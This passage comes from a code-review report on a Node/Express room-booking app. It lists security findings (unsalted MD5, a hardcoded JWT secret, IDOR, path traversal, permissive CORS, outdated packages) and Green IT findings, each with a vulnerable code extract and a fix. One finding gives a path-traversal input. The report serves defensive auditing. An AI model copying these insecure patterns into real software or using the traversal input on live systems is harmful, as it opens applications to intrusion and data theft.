- **Rule:** OWASP A10:2021 – Server-Side Request Forgery; OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports a critical SSRF advisory for request, which is deprecated, plus transitive form-data, qs and tough-cookie issues. No file in src/ requires it, so it adds attack surface for nothing.
- **Extract:**

  ```
  "request": "2.88.0",
  ```
- **Fix:** Remove it: `npm uninstall request`, after confirming with `grep -r "require(\"request\")" src` that nothing uses it.
- **Verification:** confirmed by review (severity revised: 🔴 Critical → 🟠 Major) — request 2.88.0 is declared at line 23 and no file in the repository requires it (only node-serialize, lodash and others are required), so it is never loaded at runtime. The package is installed by the Dockerfile's npm install with transitive advisories, but without any code path the exploitability is nil, so critical is lowered to major.

### SEC-19 · 🟠 Major · sqlite3 4.0.6 has high-severity advisories (vulnerable node-pre-gyp and request)

- **Where:** `package.json:25`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports sqlite3 2.2.0 to 5.0.2 as vulnerable, through the node-pre-gyp chain (tar) and request. The 4.0.6 build also relies on native compilation against old Node ABIs, which the node:latest base image does not support out of the box.
- **Extract:**

  ```
  "sqlite3": "4.0.6"
  ```
- **Fix:** Upgrade to a current maintained sqlite3 release (the 5.x line or later, after checking the install on the chosen Node version), then re-run `npm audit` and confirm the advisories are gone.
- **Verification:** confirmed by review — sqlite3 4.0.6 is pinned at line 25 and used in src/db.js, an old release with known transitive advisories via node-pre-gyp. The Dockerfile uses FROM node:latest, so the claim about native build incompatibility is unverified but does not change the major rating.

### SEC-20 · 🟠 Major · Hardcoded fallback JWT signing secret

- **Where:** `src/routes/auth.js:8`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP JWT Cheat Sheet (secret management)
- **Finding:** When JWT_SECRET is missing, tokens are signed with a public, guessable string. Any deployment that forgets the variable accepts tokens forged by anyone who has read the repository. The application does not refuse to start in this case.
- **Extract:**

  ```
  const SECRET = process.env.JWT_SECRET || "res************";
  ```
- **Fix:** Remove the fallback and require the variable at startup:
  const SECRET = process.env.JWT_SECRET;
  if (!SECRET) throw new Error("JWT_SECRET must be set");
- **Verification:** confirmed by review — Line 8 falls back to the literal "res************" when JWT_SECRET is unset, and nothing in the code refuses to start in that case. A local .env sets JWT_SECRET, which mitigates it for this deployment only, so the issue is conditional and stays major.

### SEC-21 · 🟠 Major · Passwords hashed with unsalted MD5

- **Where:** `src/routes/auth.js:11`
- **Rule:** OWASP A02:2021 – Cryptographic Failures; OWASP Password Storage Cheat Sheet
- **Finding:** User passwords are stored as a fast, unsalted MD5 digest, used both at registration (line 18) and at login (line 29). Identical passwords give identical hashes, and rainbow tables or GPU brute force recover most of them in seconds once the users table is read (for example through the SQL injection flaws above).
- **Extract:**

  ```
  return crypto.createHash("md5").update(motDePasse).digest("hex");
  ```
- **Fix:** Use a salted, slow password hash such as bcrypt or argon2, and compare with the library's verify function:
  const bcrypt = require("bcrypt");
  const hash = await bcrypt.hash(motDePasse, 12);  // at registration
  const ok = await bcrypt.compare(motDePasse, row.mot_de_passe);  // at login
  Migrate existing hashes on the next successful login.
- **Verification:** confirmed by review — The hacher function on line 11 is a plain unsalted MD5 digest, used on registration (line 18) and login (line 29). No other hashing or salting is applied anywhere in the file.

### SEC-22 · 🟠 Major · No limit on login attempts (no brute-force protection)

- **Where:** `src/routes/auth.js:27`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP Authentication Cheat Sheet (throttling)
- **Finding:** The login route accepts unlimited attempts per IP address or per account, with no lockout, delay or captcha. Combined with the weak MD5 hashing, a password can be guessed offline or online at full speed.
- **Extract:**

  ```
  router.post("/login", function (req, res, next) {
  ```
- **Fix:** Add a rate limiter on the route, for example express-rate-limit with a limit of 5 to 10 attempts per 15 minutes per IP and per e-mail address, and return HTTP 429 when the limit is exceeded.
- **Verification:** confirmed by review — The /login route has no lockout, delay or throttling, and the repository has no rate-limiting dependency or middleware (search for rate/limit found none; server.js applies none to /api/auth). Attempts are unlimited.

### SEC-23 · 🟠 Major · JWT issued without expiration

- **Where:** `src/routes/auth.js:38`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP JWT Cheat Sheet (token lifetime)
- **Finding:** The token has no exp claim and never expires. A token stolen once, or a role that is later revoked (for example an admin demoted in the database), stays valid indefinitely, since no revocation mechanism exists.
- **Extract:**

  ```
  const jeton = jwt.sign({ id: utilisateur.id, email: utilisateur.email, role: utilisateur.role }, SECRET);
  ```
- **Fix:** Add a short lifetime and verify it on the server side:
  const jeton = jwt.sign({ id: utilisateur.id, role: utilisateur.role }, SECRET, { expiresIn: "1h", algorithm: "HS256" });
- **Verification:** confirmed by review — jwt.sign on line 38 passes no expiresIn option and the payload has no exp claim, so the token never expires. No revocation logic exists in the repository either.

### SEC-24 · 🟠 Major · Login response returns the full user row, including the password hash

- **Where:** `src/routes/auth.js:39`
- **Rule:** OWASP A01:2021 – Broken Access Control (excessive data exposure, OWASP API3:2023); OWASP A02:2021 – Cryptographic Failures
- **Finding:** `utilisateur` is the raw SELECT * row, so the response contains mot_de_passe (the MD5 hash), telephone and role. Any leaked response or cached client exposes credential material that can be cracked offline.
- **Extract:**

  ```
  res.json({ jeton, utilisateur });
  ```
- **Fix:** Return only the fields the client needs:
  res.json({ jeton, utilisateur: { id: utilisateur.id, email: utilisateur.email, association: utilisateur.association, role: utilisateur.role } });
- **Verification:** confirmed by review — The login query is SELECT * and the row is returned unfiltered as `utilisateur` on line 39, so the response includes mot_de_passe (the MD5 hash, which register stores in that column), telephone and role.

### SEC-25 · 🟠 Major · Path traversal allows writing CSV files outside the export directory

- **Where:** `src/routes/export.js:23`
- **Rule:** OWASP A01:2021 – Broken Access Control (path traversal); CWE-22
- **Finding:** The same unchecked `nom` value decides where the CSV is written. `nom=../public/index` with a reservations CSV overwrites or creates files outside exports/. The write is limited to a file ending in .csv and to the reservations content, which reduces the impact compared with a full file write.
- **Extract:**

  ```
  fs.writeFileSync(path.join(DOSSIER, nom + ".csv"), csv);
  ```
- **Fix:** Validate the name with a whitelist regex (letters, digits, hyphen, underscore, length limit) before building the path, and reject anything else with HTTP 400, as shown in the command injection fix.
- **Verification:** confirmed by review — The unchecked nom value determines the write path of writeFileSync (line 23), so traversal can place a .csv file outside exports/. The impact is limited to CSV content and a .csv suffix, which justifies keeping major.

### SEC-26 · 🟠 Major · Reservation detail readable by any authenticated user (IDOR)

- **Where:** `src/routes/reservations.js:12`
- **Rule:** OWASP A01:2021 – Broken Access Control (IDOR); OWASP API1:2023 – Broken Object Level Authorization
- **Finding:** GET /api/reservations/:id returns the full row (utilisateur_id, motif, tarif, statut) for any id. Iterating over integer ids lists every association's bookings. Since the JWT is not verified (see the authentification.js finding), no login is even needed.
- **Extract:**

  ```
  db.get("SELECT * FROM reservations WHERE id = ?", [req.params.id], function (err, resa) {
  ```
- **Fix:** Filter on the owner unless the caller is an admin:
  db.get("SELECT * FROM reservations WHERE id = ? AND (utilisateur_id = ? OR ? = 'admin')", [req.params.id, req.utilisateur.id, req.utilisateur.role], cb);
- **Verification:** confirmed by review — The GET /:id handler at line 12 selects the full row by req.params.id with no check against req.utilisateur, so any reservation is returned to any caller who passes the decode-only authentifier. The impact is limited to booking records, so major is retained rather than critical.

### SEC-27 · 🟠 Major · Any authenticated user can delete any reservation (no ownership check)

- **Where:** `src/routes/reservations.js:53`
- **Rule:** OWASP A01:2021 – Broken Access Control (IDOR); OWASP API1:2023 – Broken Object Level Authorization
- **Finding:** DELETE removes a reservation by id, with no check that the caller owns it. Any user, or anyone with a forged token, can cancel the bookings of other associations, and the code returns 204 even when no row was deleted, so the attacker gets no feedback.
- **Extract:**

  ```
  db.run("DELETE FROM reservations WHERE id = ?", [req.params.id], function (err) {
  ```
- **Fix:** Restrict the delete to the owner or an admin:
  db.run("DELETE FROM reservations WHERE id = ? AND (utilisateur_id = ? OR ? = 'admin')", [req.params.id, req.utilisateur.id, req.utilisateur.role], function (err) { ... });
  and return 404 when this.changes === 0.
- **Verification:** confirmed by review — The DELETE handler at line 53 removes the row by id with no ownership check, and it returns 204 regardless of whether a row was deleted (line 55). The only gate is the decode-only authentifier, so any caller can cancel others' reservations.

### SEC-28 · 🟠 Major · Unauthenticated listing of every salle with all reservations and their owners

- **Where:** `src/routes/salles.js:14`
- **Rule:** OWASP A01:2021 – Broken Access Control; OWASP API3:2023 – Broken Object Property Level Authorization
- **Finding:** GET /api/salles has no authentication and embeds each salle's full reservation rows (utilisateur_id, motif, statut, tarif) in the response. Booking patterns and the internal identifiers of the associations are public. The query also uses string concatenation for salle.id; that value comes from the database, so the risk is limited, but it sets a bad pattern.
- **Extract:**

  ```
  db.all("SELECT * FROM reservations WHERE salle_id = " + salle.id, function (err2, resas) {
  ```
- **Fix:** Return only public fields (salle id, name, capacity, and for each reservation debut and fin with no owner or motif), and parameterise the query:
  db.all("SELECT id, debut, fin FROM reservations WHERE salle_id = ?", [salle.id], cb);
- **Verification:** confirmed by review — GET /api/salles is mounted at server.js line 31 with no authentication, and line 14 runs SELECT * FROM reservations for each salle, which is embedded in the response (utilisateur_id, motif, statut, tarif). The README documents the listing as public, so the impact is partial (booking patterns and user identifiers exposed), which fits major; the concatenated salle.id is DB-sourced and low risk as the finding itself notes.

### SEC-29 · 🟠 Major · Error handler returns stack traces and internal messages to the client

- **Where:** `src/server.js:41`
- **Rule:** OWASP A05:2021 – Security Misconfiguration; OWASP Error Handling Cheat Sheet
- **Finding:** Every unhandled error returns the full JavaScript stack trace (file paths, line numbers, module versions) and the raw error message, which in this code includes SQL error text. This helps an attacker map the server and tune the injection attacks above.
- **Extract:**

  ```
  res.status(500).json({ erreur: err.message, pile: err.stack });
  ```
- **Fix:** Log the error server-side and return a generic message:
  app.use(function (err, req, res, next) {
    console.error(err);
    res.status(err.status || 500).json({ erreur: "Erreur interne du serveur" });
  });
- **Verification:** confirmed by review — The global error handler at line 41 returns err.message and err.stack in the JSON body for every error, and no other error middleware overrides it. Stack traces and raw SQL error text reach clients, which is an information leak that needs an error to be triggered.

### SEC-30 · 🟠 Major · Plaintext password written to the application logs at registration

- **Where:** `src/utils/mail.js:20`
- **Rule:** OWASP A09:2021 – Security Logging and Monitoring Failures (sensitive data in logs); OWASP Logging Cheat Sheet
- **Finding:** The welcome helper receives { id, email, association, motDePasse } from auth.js line 21 and logs it as JSON. Every new account's clear-text password ends up in the stdout logs, the morgan/log collectors and any log backup.
- **Extract:**

  ```
  console.log("Nouveau compte :", JSON.stringify(utilisateur));
  ```
- **Fix:** Log only non-sensitive identifiers, and remove the password from the object passed to the mail helper:
  console.log("Nouveau compte :", utilisateur.id);
  and in auth.js line 21 pass { id: this.lastID, email, association } without motDePasse.
- **Verification:** confirmed by review — auth.js line 21 passes motDePasse (the clear-text password from req.body) into mail.bienvenue, and line 20 of mail.js logs JSON.stringify of that object to the console. Clear-text passwords of new accounts are therefore written to logs; major severity fits a conditional, partial impact.

### SEC-31 · 🟡 Minor · No lockfile: dependency versions are not pinned in the repository

- **Where:** repository as a whole
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; OWASP A08:2021 – Software and Data Integrity Failures
- **Finding:** No package-lock.json is committed, and the Dockerfile runs `npm install`, which resolves the transitive dependencies anew at each build. The build is not reproducible, and a compromised or malicious new release of a transitive package enters the image without review. The audit results also cover transitive packages that change over time.
- **Fix:** Run `npm install` once, commit package-lock.json, and build with `npm ci --omit=dev` in the Dockerfile instead of `npm install`.
- **Verification:** confirmed by review — The file list has no package-lock.json, yarn.lock or pnpm-lock.yaml, and Dockerfile line 5 runs `RUN npm install`, which re-resolves transitive dependencies at each build. Direct dependencies are exact-pinned in package.json, which limits the impact to transitive packages, so the minor severity is kept.

### SEC-32 · 🟡 Minor · Unpinned base image (node:latest)

- **Where:** `Dockerfile:1`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; OWASP Docker Security Cheat Sheet (pin image versions)
- **Finding:** `node:latest` changes with every upstream release, so builds are not reproducible and a new major Node version (or a compromised tag) can enter the image without review. The old packages in this project (sqlite3 4.0.6 in particular) need a specific Node ABI to compile.
- **Extract:**

  ```
  FROM node:latest
  ```
- **Fix:** Pin a supported LTS image, ideally with a digest:
  FROM node:20-bookworm-slim
- **Verification:** confirmed by review — Line 1 is `FROM node:latest`, an unpinned tag that moves with upstream releases, so builds are not reproducible. Impact is a supply-chain and reproducibility deviation rather than a direct exploit, so minor is appropriate.

### SEC-33 · 🟡 Minor · Container runs as root with the nodemon development server

- **Where:** `Dockerfile:8`
- **Rule:** OWASP A05:2021 – Security Misconfiguration; OWASP Docker Security Cheat Sheet (least privilege, USER)
- **Finding:** No USER instruction exists, so the Node process runs as root, and the CMD starts `npm run dev`, which runs nodemon (a file watcher, listed in dependencies) instead of `node src/server.js`. A code-execution flaw (see the node-serialize finding) then gives root inside the container, and the dev server increases the attack surface.
- **Extract:**

  ```
  CMD ["npm", "run", "dev"]
  ```
- **Fix:** Run as the unprivileged node user and start the production entry point:
  USER node
  CMD ["node", "src/server.js"]
- **Verification:** confirmed by review — The Dockerfile has no USER instruction, so the process runs as root, and line 8 runs `npm run dev`, which maps to `nodemon src/server.js` in package.json. nodemon is listed under "dependencies", so the claim holds; the impact is a least-privilege deviation, hence minor.

### SEC-34 · 🟡 Minor · cookie-parser 1.4.3 has a low-severity advisory via the cookie package

- **Where:** `package.json:13`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports cookie-parser 1.0.1 to 1.4.6 as vulnerable through the cookie dependency. The impact is low, but the cookie data is parsed on every request (server.js line 25).
- **Extract:**

  ```
  "cookie-parser": "1.4.3",
  ```
- **Fix:** Update the pin: "cookie-parser": "1.4.7"
- **Verification:** confirmed by review — cookie-parser 1.4.3 is pinned at line 13 and applied globally in server.js line 25, so the cookie dependency is in the request path. The advisory is low severity, so minor is the correct rating.

### SEC-35 · 🟡 Minor · jsonwebtoken 8.5.0 has high-severity advisories (algorithm confusion, insecure default verify)

- **Where:** `package.json:16`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP A06:2021 – Vulnerable and Outdated Components
- **Finding:** npm audit reports jsonwebtoken <=8.5.1 with a signature validation bypass through the insecure default algorithm in jwt.verify(), and RSA-to-HMAC key confusion. The package is used in auth.js and in the middleware, so token validation depends on it directly.
- **Extract:**

  ```
  "jsonwebtoken": "8.5.0",
  ```
- **Fix:** Update to "jsonwebtoken": "9.0.3" (major version change: pass `algorithms: ["HS256"]` explicitly to jwt.verify, as in the middleware fix).
- **Verification:** confirmed by review (severity revised: 🟠 Major → 🟡 Minor) — jsonwebtoken 8.5.0 is pinned at line 16 and used in auth.js (sign) and in middleware/authentification.js. The middleware calls jwt.decode, not jwt.verify, so the verify-related advisory is not reached through this code; the outdated version stands but the exploitability claim is overstated and severity is lowered to minor.

### SEC-36 · 🟡 Minor · nodemon 2.0.2 (development tool) is in production dependencies with a moderate advisory

- **Where:** `package.json:22`
- **Rule:** OWASP A06:2021 – Vulnerable and Outdated Components; OWASP A05:2021 – Security Misconfiguration
- **Finding:** npm audit reports nodemon 1.3.5 to 2.0.16 (and 2.0.18) as vulnerable via update-notifier and its transitive packages (including the high-severity tar and path-to-regexp chain). The tool is a development watcher, but it is declared as a runtime dependency, so `npm install` in the image installs it on the production server.
- **Extract:**

  ```
  "nodemon": "2.0.2",
  ```
- **Fix:** Move it to devDependencies and update: `npm uninstall nodemon && npm install --save-dev nodemon@2.0.22`.
- **Verification:** confirmed by review — nodemon 2.0.2 is listed at line 22 under "dependencies" and is used only by the "dev" script (line 8), while the Dockerfile runs a plain npm install, so it lands in the production image with its transitive advisories. The impact of a dev watcher's advisories is low, so minor is kept.

### SEC-37 · 🟡 Minor · Login error messages reveal whether an e-mail account exists

- **Where:** `src/routes/auth.js:34`
- **Rule:** OWASP A07:2021 – Identification and Authentication Failures; OWASP Authentication Cheat Sheet (generic error messages)
- **Finding:** The two distinct messages let anyone enumerate the registered associations' e-mail addresses without a password. The enumeration is combined with the absence of rate limiting.
- **Extract:**

  ```
  res.status(401).json({ erreur: existe ? "Mot de passe incorrect" : "Aucun compte pour cet e-mail" });
  ```
- **Fix:** Return one generic message for every failed login, for example "E-mail ou mot de passe incorrect", with HTTP 401, and drop the second query on line 33.
- **Verification:** confirmed by review — Line 34 returns "Mot de passe incorrect" when the account exists and "Aucun compte pour cet e-mail" otherwise, so the response distinguishes registered addresses. Impact is limited, which keeps it minor.

### SEC-38 · 🟡 Minor · Reservation duration check bypassed by reversed or invalid dates

- **Where:** `src/routes/reservations.js:22`
- **Rule:** OWASP A03:2021 – Injection (input validation); OWASP Input Validation Cheat Sheet
- **Finding:** The 72-hour limit is only checked as an upper bound. A `fin` earlier than `debut` gives a negative difference and is accepted, and invalid dates (moment is invalid) make toISOString() throw on line 27, which returns a 500 with a stack trace. salle_id and motif are also stored without any type or length validation.
- **Extract:**

  ```
  if (fin.diff(debut, "hours") > 72) {
  ```
- **Fix:** Validate the input before use:
  if (!debut.isValid() || !fin.isValid() || fin.isSameOrBefore(debut)) return res.status(400).json({ erreur: "Dates invalides" });
  and check that salle_id is a positive integer and motif is a bounded string.
- **Verification:** confirmed by review — The check at line 22 is only an upper bound, so a fin earlier than debut yields a negative diff and passes; this part is real. The claim that invalid dates make toISOString() throw on line 27 is inaccurate: moment 2.24.0 (package.json) returns null for invalid dates, and the debut/fin columns have no NOT NULL constraint (db.js lines 31-32), so no 500 is produced there.

### SEC-39 · 🟡 Minor · No security headers middleware (helmet) on the Express application

- **Where:** `src/server.js:19`
- **Rule:** OWASP A05:2021 – Security Misconfiguration; OWASP HTTP Headers Cheat Sheet
- **Finding:** The application sends no security headers (X-Content-Type-Options, X-Frame-Options or frame-ancestors, Strict-Transport-Security, Content-Security-Policy, Referrer-Policy), and Express advertises itself through X-Powered-By. helmet is not in package.json.
- **Extract:**

  ```
  const app = express();
  ```
- **Fix:** Add helmet before the routes:
  const helmet = require("helmet");
  app.use(helmet());
  app.disable("x-powered-by");
  and declare helmet in package.json.
- **Verification:** confirmed by review — The Express app at line 19 has no helmet or equivalent middleware, and package.json does not list helmet. Security headers are absent and X-Powered-By is left at its default, which is a minor hardening gap.

### SEC-40 · 🟡 Minor · CORS allows every origin with credentials

- **Where:** `src/server.js:21`
- **Rule:** OWASP A05:2021 – Security Misconfiguration; OWASP A01:2021 – Broken Access Control
- **Finding:** Any website is allowed to call the API cross-origin, and credentials are declared as allowed. Browsers refuse a wildcard origin with credentials, so the intent is not met in practice, but the configuration exposes the API to any origin that a later change could pair with credentialed requests (the prefs cookie is sent with every request).
- **Extract:**

  ```
  app.use(cors({ origin: "*", credentials: true }));
  ```
- **Fix:** List the trusted front-end origins explicitly, and only enable credentials for them:
  app.use(cors({ origin: ["https://reservsalles.villebrune.example"], credentials: true }));
- **Verification:** confirmed by review (severity revised: 🟠 Major → 🟡 Minor) — Line 21 sets origin "*" with credentials true, which is a misconfiguration. The finding itself admits that browsers reject a wildcard origin with credentials, so the practical impact is low and the severity is downgraded from major to minor.

### SEC-41 · 🟡 Minor · JSON and form bodies accepted up to 50 MB

- **Where:** `src/server.js:23`
- **Rule:** OWASP A04:2021 – Insecure Design (resource exhaustion); CWE-400
- **Finding:** The public API parses request bodies of up to 50 MB for JSON and for urlencoded data (also on line 24). A few concurrent requests are enough to exhaust the memory of the single Node process. None of the routes needs more than a few kilobytes.
- **Extract:**

  ```
  app.use(bodyParser.json({ limit: "50mb" }));
  ```
- **Fix:** Reduce the limit to what the forms need, for example "100kb", on both body parsers:
  app.use(bodyParser.json({ limit: "100kb" }));
  app.use(bodyParser.urlencoded({ extended: true, limit: "100kb" }));
- **Verification:** confirmed by review — Line 23 sets bodyParser.json limit to 50mb, and line 24 does the same for urlencoded bodies, on a public API with no rate limiting. This is a real resource-exhaustion exposure, but it needs concurrent requests, so the minor severity is kept.

### SEC-42 · 🟡 Minor · SMTP connection does not require TLS

- **Where:** `src/utils/mail.js:7`
- **Rule:** OWASP A02:2021 – Cryptographic Failures (TLS enforcement); OWASP Transport Layer Security Cheat Sheet
- **Finding:** Port 587 uses opportunistic STARTTLS: if an attacker strips the STARTTLS offer, nodemailer falls back to plaintext and sends SMTP_USER and SMTP_PASSWORD in clear. Nothing in the transport forces encryption.
- **Extract:**

  ```
  port: 587,
  ```
- **Fix:** Force the upgrade and certificate validation:
  port: 587, secure: false, requireTLS: true, tls: { rejectUnauthorized: true },
- **Verification:** confirmed by review — The transport on lines 5-12 sets port 587 with no secure or requireTLS option, so it relies on opportunistic STARTTLS as the finding states. This is a deviation from good practice with a conditional (active downgrade) risk, so minor severity is appropriate.

## Green IT — 19 findings

### GREEN-01 · 🟠 Major · Reminder job loads the whole reservations table on every run

- **Where:** `src/jobs/rappels.js:7`
- **Rule:** CNUMR BP (back-end: ne charger que les données utiles, filtrer en SQL); RGESN (Back-end: traitements inutiles)
- **Finding:** The query has no WHERE clause, so every run loads all reservations ever made, including past ones and those whose reminder has already been sent (rappel_envoye = 1). The filtering on the 24-hour window and on the flag is then done in JavaScript, so the work grows with the history.
- **Extract:**

  ```
  db.all("SELECT * FROM reservations", function (err, resas) {
  ```
- **Fix:** Filter in SQL so that only the reservations to remind are loaded:
  db.all("SELECT r.*, u.email FROM reservations r JOIN utilisateurs u ON u.id = r.utilisateur_id WHERE r.rappel_envoye = 0 AND r.debut > ? AND r.debut <= ?", [maintenant, dans24h], function (err, resas) { ... });
- **Verification:** confirmed by review — Line 7 is `db.all("SELECT * FROM reservations", ...)` with no WHERE clause, and the 24-hour window and rappel_envoye filtering happen afterwards in JavaScript (lines 12-13). Every run therefore loads the full history, which is distinct from the frequency issue in GREEN-03.

### GREEN-02 · 🟠 Major · N+1 queries and per-row writes in the reminder job

- **Where:** `src/jobs/rappels.js:10`
- **Rule:** CNUMR BP (back-end: pas de requête dans une boucle, jointure SQL); RGESN (Back-end: requêtes)
- **Finding:** For each reservation in the table, a separate SELECT on utilisateurs is issued inside forEach, and an UPDATE is issued per reminder (line 15). With N reservations, the job runs N+1 queries every 10 seconds. A single JOIN would do the same work in one query.
- **Extract:**

  ```
  db.get("SELECT * FROM utilisateurs WHERE id = ?", [resa.utilisateur_id], function (err2, utilisateur) {
  ```
- **Fix:** Join the user in the initial query (see the previous finding) and update the sent reminders in one statement, for example: UPDATE reservations SET rappel_envoye = 1 WHERE id IN (...)
- **Verification:** confirmed by review — Inside the forEach at line 9, line 10 issues a separate `SELECT * FROM utilisateurs WHERE id = ?` per reservation, and line 15 issues an UPDATE per reminder sent. This is an N+1 pattern that a JOIN would avoid, and it runs on the 10-second schedule.

### GREEN-03 · 🟠 Major · Reminder job polls every 10 seconds

- **Where:** `src/jobs/rappels.js:23`
- **Rule:** CNUMR BP (back-end: tâches planifiées à fréquence adaptée); RGESN (Back-end: traitements inutiles)
- **Finding:** A full scan of the reservations table, plus one user query per row, runs every 10 seconds, around the clock, even though a reminder only needs to be sent once in the 24 hours before a booking. Most of that work produces nothing.
- **Extract:**

  ```
  setInterval(verifier, 10 * 1000);
  ```
- **Fix:** Run the job once a few minutes or hours apart, and only select the reservations that actually need a reminder:
  setInterval(verifier, 15 * 60 * 1000);
- **Verification:** confirmed by review — The line reads `setInterval(verifier, 10 * 1000)` and demarrer() is called unconditionally from src/server.js:48, so the full verification runs every 10 seconds. A reminder only matters in a 24-hour window, so most runs produce no output.

### GREEN-04 · 🟠 Major · Archive export loads the whole reservations table into memory

- **Where:** `src/routes/export.js:16`
- **Rule:** CNUMR BP (back-end: pagination/traitement par lots des gros volumes); RGESN (Back-end: traitements)
- **Finding:** The export reads every reservation ever made into one array and then builds the whole CSV as a single string in memory. Memory use and response time grow with the full history on each call, and the request can exhaust the process on a large table.
- **Extract:**

  ```
  db.all("SELECT * FROM reservations", function (err, lignes) {
  ```
- **Fix:** Stream the rows instead of buffering them: use db.each() or a cursor and write each line to a fs.createWriteStream, optionally filtering by period (WHERE debut BETWEEN ? AND ?).
- **Verification:** confirmed by review — SELECT * FROM reservations loads every row into the lignes array (line 16) and the whole CSV is built in memory before writing. This is an admin-triggered, on-demand endpoint, so the impact is significant on large tables but not a recurring waste, which keeps it at major.

### GREEN-05 · 🟠 Major · Export download reads the whole file synchronously into memory

- **Where:** `src/routes/export.js:33`
- **Rule:** CNUMR BP (back-end: pas de lecture synchrone bloquante; streaming des fichiers); RGESN (Back-end: traitements)
- **Finding:** readFileSync loads the entire export into memory and blocks the Node event loop until it is read, so one large download stalls every concurrent request. The file is then copied again by res.send.
- **Extract:**

  ```
  const contenu = fs.readFileSync(fichier);
  ```
- **Fix:** Stream the file instead of buffering it:
  router.get("/fichier", function (req, res, next) {
    res.download(path.join(DOSSIER, path.basename(req.query.nom)), next);
  });
- **Verification:** confirmed by review — fs.readFileSync (line 33) loads the entire export into memory and blocks the event loop during the read, as described. The claim that res.send copies the buffer again is imprecise, but the blocking, large-file problem is real, so major is kept.

### GREEN-06 · 🟠 Major · N+1 queries and unbounded load in GET /api/salles

- **Where:** `src/routes/salles.js:14`
- **Rule:** CNUMR BP (back-end: requêtes groupées, pagination, pas de requête dans une boucle); RGESN (Back-end: traitements et requêtes)
- **Finding:** The handler runs one query per room inside forEach (N+1), and each query is a full scan of reservations because salle_id is not indexed. Every request returns the entire reservation history of every room with no limit or date filter (past bookings included), so the cost grows with both the number of rooms and the history size.
- **Extract:**

  ```
  db.all("SELECT * FROM reservations WHERE salle_id = " + salle.id, function (err2, resas) {
  ```
- **Fix:** Fetch the data in one query and group it in memory, with a limit on the period returned:
  db.all("SELECT * FROM reservations WHERE debut >= ? ORDER BY debut LIMIT ?", [debutPeriode, limite], function (err, resas) { /* group by salle_id in JS */ });
- **Verification:** confirmed by review — Lines 13-14 issue one db.all query per salle inside forEach, which is an N+1 pattern. The schema in db.js defines no index on reservations.salle_id (no CREATE INDEX anywhere in the repo), and the query has no LIMIT or date filter, so the full history is loaded each time. The impact grows with rooms and history size, which fits major rather than critical.

### GREEN-07 · 🟠 Major · No response compression middleware on the API

- **Where:** `src/server.js:19`
- **Rule:** RGESN (Hébergement: compression des réponses gzip/brotli); CNUMR BP (compression HTTP)
- **Finding:** No compression middleware is registered, so the JSON responses, including the room list with all reservations (src/routes/salles.js), and the CSV exports go out uncompressed. Text JSON typically compresses by a large factor, so every API call transfers more data than needed.
- **Extract:**

  ```
  const app = express();
  ```
- **Fix:** Add the compression middleware before the routes (npm install compression):
  const compression = require("compression");
  app.use(compression());
- **Verification:** confirmed by review — No compression middleware is registered in src/server.js, and a repository-wide search finds no gzip, compression or proxy configuration. The salles route returns the full room list with all reservations uncompressed, so the major severity is kept.

### GREEN-08 · 🟡 Minor · Generated export files not excluded from version control

- **Where:** `.gitignore:2`
- **Rule:** CNUMR BP (développement: ne pas versionner les fichiers générés)
- **Finding:** Only node_modules/ and data/ are ignored. The CSV and ZIP files generated into exports/ (which contain reservation data) can therefore be committed by mistake, adding binary weight to the repository and leaking personal data.
- **Extract:**

  ```
  data/
  ```
- **Fix:** Add the generated export files to .gitignore while keeping the placeholder:
  exports/*
  !exports/.gitkeep
- **Verification:** confirmed by review — .gitignore only contains node_modules/ and data/, while src/routes/export.js writes CSV and ZIP files into exports/ (only exports/.gitkeep exists in the repository), so generated reservation exports are not ignored and could be committed by mistake. The finding is a minor hygiene deviation; its Green IT framing is loose, and the personal-data aspect is secondary to the versioning concern.

### GREEN-09 · 🟡 Minor · No lockfile: dependency tree not reproducible and not cacheable

- **Where:** repository as a whole
- **Rule:** CNUMR BP (dépendances: installations reproductibles et mises en cache)
- **Finding:** The repository has no package-lock.json. Each "npm install" in the Dockerfile re-resolves the semver ranges, so the installed tree changes over time, and CI or Docker layers cannot reuse a stable dependency cache.
- **Fix:** Generate and commit the lockfile (npm install --package-lock-only), then use "npm ci --omit=dev" in the Dockerfile and CI so that the install is reproducible and cacheable.
- **Verification:** confirmed by review — No lockfile exists in the repository and the Dockerfile runs `npm install` (line 5), so the installed tree is re-resolved at each build. The impact is limited to reproducibility and caching of the dependency layer, which is a minor Green IT deviation; the cache claim is somewhat overstated since `COPY . .` precedes the install and already invalidates it on any source change.

### GREEN-10 · 🟡 Minor · Unpinned full base image node:latest, single stage

- **Where:** `Dockerfile:1`
- **Rule:** RGESN (Hébergement: poids et sobriété des images/déploiement); CNUMR BP (build et conteneurs)
- **Finding:** The image is built from the full, unpinned node:latest image (a Debian-based image of several hundred MB) with a single stage, so the build toolchain and every dependency end up in the runtime image. Each rebuild may also pull a different base, which makes the image heavier and non-reproducible.
- **Extract:**

  ```
  FROM node:latest
  ```
- **Fix:** Pin a slim base and use a multi-stage build so that only production files reach the final image:
  FROM node:20-alpine AS build
  WORKDIR /app
  COPY package*.json ./
  RUN npm ci --omit=dev
  COPY src ./src
  FROM node:20-alpine
  WORKDIR /app
  COPY --from=build /app /app
  CMD ["node", "src/server.js"]
- **Verification:** confirmed by review (severity revised: 🟠 Major → 🟡 Minor) — The Dockerfile is single-stage on `FROM node:latest`, so build tooling (needed for compiling sqlite3 4.0.6) stays in the runtime image, which is a real weight issue. The impact is a one-time image size and pull cost per deployment rather than systematic waste, so major is downgraded to minor.

### GREEN-11 · 🟡 Minor · COPY . . before npm install: cache invalidated and host artefacts copied into the image

- **Where:** `Dockerfile:4`
- **Rule:** CNUMR BP (build et conteneurs: cache de couches, images légères)
- **Finding:** Copying the whole context before "npm install" means any source edit invalidates the dependency layer, so every build reinstalls all packages. With no .dockerignore, host node_modules/, the local data/ SQLite database and .git are also copied into the image, adding weight.
- **Extract:**

  ```
  COPY . .
  ```
- **Fix:** Copy the manifests first and exclude host artefacts with a .dockerignore (node_modules, data, exports, .git, .env):
  COPY package*.json ./
  RUN npm ci --omit=dev
